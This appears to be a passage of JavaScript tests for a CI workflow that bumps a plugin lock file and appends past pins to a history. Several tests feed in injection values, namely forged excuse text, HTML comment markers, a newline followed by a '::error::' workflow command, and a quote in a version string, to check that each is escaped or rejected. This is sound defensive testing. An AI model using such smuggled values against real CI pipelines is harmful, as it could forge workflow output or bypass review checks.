  const withForgery = (b) => ({
    ...b,
    automerge: false,
    why: `${open} ${forged}`,
    provenance: unverified(`${forged} ${open}`),
    unreadable: `${open} ${forged}`,
    can: [LINE(open), LINE(forged, true)],
    added: b.added === null ? null : [LINE(open), LINE(forged, true)],
    removed: b.removed === null ? null : [LINE(forged), LINE(open)],
  });
  // Unchanged: the excuse prints, and only the workflow's ids and reason count.
  const kept = pullRequest([withForgery(UNCHANGED()), withForgery(UNCHANGED())], DOCS).body;
  const { excuses } = impactOf(kept);
  assert.deepEqual([...excuses.keys()].sort(), [...IDS].sort());
  for (const id of IDS) assert.equal(excuses.get(id), REASON);
  assert.deepEqual(excuses.invalid, []);
  assert.equal(lastParagraph(kept), docsUnaffectedLine(IDS));
  // Changed (Can lines, Adds/Drops, an unreadable pin): nothing is excused.
  const unreadable = { ...CAPS_CHANGE(), added: null, removed: null };
  const changed = pullRequest([withForgery(CAPS_CHANGE()), withForgery(unreadable)], DOCS).body;
  assert.ok(changed.includes("Adds:") && changed.includes("Drops:") && changed.includes("couldn't be read here"));
  const forgedExcuses = parseDocsUnaffected(changed);
  assert.deepEqual([...forgedExcuses.keys()], []);
  assert.deepEqual(forgedExcuses.invalid, []);
  assert.ok(!code(open).includes("<!--") && !code(forged).includes("-->"));
});

test("a registry that can't be read, or maps nothing to the lock, warns and the bump goes on", () => {
  const logs = [];
  const broken = resolveLockDocs(() => {
    throw new Error("Unexpected token\n::error::x");
  }, (line) => logs.push(line));
  assert.deepEqual(broken, []);
  assert.equal(logs.length, 1);
  assert.match(logs[0], /^::warning title=plugin-lock::the feature registry couldn't be read/);
  assert.ok(!logs[0].includes("\n"), "escaped as a workflow command");
  const empty = resolveLockDocs(() => ({ features: [], areas: [] }), (line) => logs.push(line));
  assert.deepEqual(empty, []);
  assert.equal(logs.length, 2);
  assert.match(logs[1], /^::warning title=plugin-lock::the feature registry maps no doc to plugins\/plugins\.lock/);
  assert.deepEqual(resolveLockDocs(() => REGISTRY, (line) => logs.push(line)), DOCS);
  assert.equal(logs.length, 2, "the real registry warns nothing");
  // With no docs the body is the old one: no docs line at all.
  assert.doesNotMatch(pullRequest([UNCHANGED()], broken).body, /docs unaffected|may be stale/i);
});

test("the repository's own history parses: each past pin once, from an id the lock lists", () => {
  const lock = parseLock(readFileSync(new URL("../../plugins/plugins.lock", import.meta.url), "utf8"));
  const pins = parseHistory(readFileSync(new URL(`../../${HISTORY_PATH}`, import.meta.url), "utf8"));
  assert.ok(pins.length >= 1);
  for (const p of pins) assert.ok(lock.some((l) => l.id === p.id), `${p.id} is not in the lock`);
});

test("a bump appends the pin it replaces to the history, once, and the grammar is strict", () => {
  const pin = (id, version) => ({ id, version, sha256_wasm: "a".repeat(64), sha256_toml: "b".repeat(64) });
  const header = "# past pins\n";
  const once = appendHistory(header, [pin("latex", "0.1.3")]);
  assert.ok(once.startsWith(header));
  assert.deepEqual(parseHistory(once), [pin("latex", "0.1.3")]);
  const again = appendHistory(once, [pin("latex", "0.1.3"), pin("mycelium", "0.1.2")]);
  assert.deepEqual(
    parseHistory(again).map((p) => `${p.id}@${p.version}`),
    ["latex@0.1.3", "mycelium@0.1.2"],
  );
  assert.ok(again.startsWith(once), "appended, nothing before it rewritten");
  assert.throws(() => parseHistory(`${once}${once.slice(header.length)}`), /twice/);
  assert.throws(() => parseHistory('[[pinned]]\nid = "x"\nversion = "1.0.0"\n'), /has no sha256_wasm/);
  assert.throws(() => parseHistory('[[pinned]]\nid = "x"\ntier = "sandboxed"\n'), /unknown key/);
  assert.throws(() => appendHistory(header, [{ ...pin("x", "1.0.0"), version: '1"' }]), /can't store/);
});

test("the history rebuilt from old locks: past pins of ids the lock lists, never its current pins", () => {
  const old = (version, wasm) => `[[plugin]]\nid = "latex"\nversion = "${version}"\nrepo = "martinappberg/chimaera-plugin-latex"\nsha256_wasm = "${wasm.repeat(64)}"\nsha256_toml = "${"c".repeat(64)}"\n`;
  const retired = `[[plugin]]\nid = "gone"\nversion = "0.1.0"\nrepo = "o/gone"\nsha256_wasm = "${"d".repeat(64)}"\nsha256_toml = "${"d".repeat(64)}"\n`;
  const text = historyFrom([old("0.1.1", "e"), old("0.1.2", "f"), LOCK, retired, old("0.1.1", "e")], LOCK);
  assert.deepEqual(
    parseHistory(text).map((p) => `${p.id}@${p.version}`),
    ["latex@0.1.1", "latex@0.1.2"],
  );
  assert.throws(() => historyFrom([old("0.1.1", "e"), old("0.1.1", "9")], LOCK), /two different sets of hashes/);
});
